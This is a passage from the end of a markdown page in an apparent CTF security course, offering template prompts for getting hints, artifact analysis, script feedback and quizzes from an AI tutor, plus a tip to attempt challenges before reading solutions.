Without giving me the answer, what approach should I consider next?"

"I found [ARTIFACT]. Help me analyze it:
[PASTE OUTPUT]
What am I looking at and what should I check?"

"I'm writing a script to automate [TASK]. Here's what I have:
[PASTE CODE]
How can I make it more efficient or handle edge cases?"

"Quiz me on [TOPIC] — ask me 5 questions that test whether I'm ready 
for the [BEGINNER/INTERMEDIATE/ADVANCED] CTF challenges on this topic."
```

---

> **⚡ Pro Tip:** Don't just read the solutions — attempt each challenge first. The learning happens in the struggle. Hints are there to prevent complete frustration, not to shortcut the process.

**[🔙 Back to Module 07](./module-07-defense-forensics.md)** | **[🔙 Course Home](../README.md)**
